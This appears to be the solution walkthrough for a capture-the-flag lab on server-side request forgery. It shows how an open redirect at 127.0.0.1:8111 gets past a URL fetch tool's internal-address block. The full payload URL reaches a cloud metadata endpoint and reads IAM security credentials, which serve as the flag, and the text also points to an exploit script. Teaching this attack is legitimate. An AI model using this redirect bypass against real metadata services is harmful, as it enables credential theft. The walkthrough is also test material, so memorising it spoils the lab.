# Walkthrough

1. Call `fetch_status` with the metadata URL. It is refused ("blocked: internal address").
2. The partner status site at 127.0.0.1:8111 has an open redirect at `/r?to=<url>`.
3. Call `fetch_status` with `http://127.0.0.1:8111/r?to=http://127.0.0.1:8101/latest/meta-data/iam/security-credentials/lab-role`.
   The input check passes (the host and port are not blocked), httpx follows the 302, and the response holds `SecretAccessKey`, which is the flag.

Run it: `python solution/exploit.py`
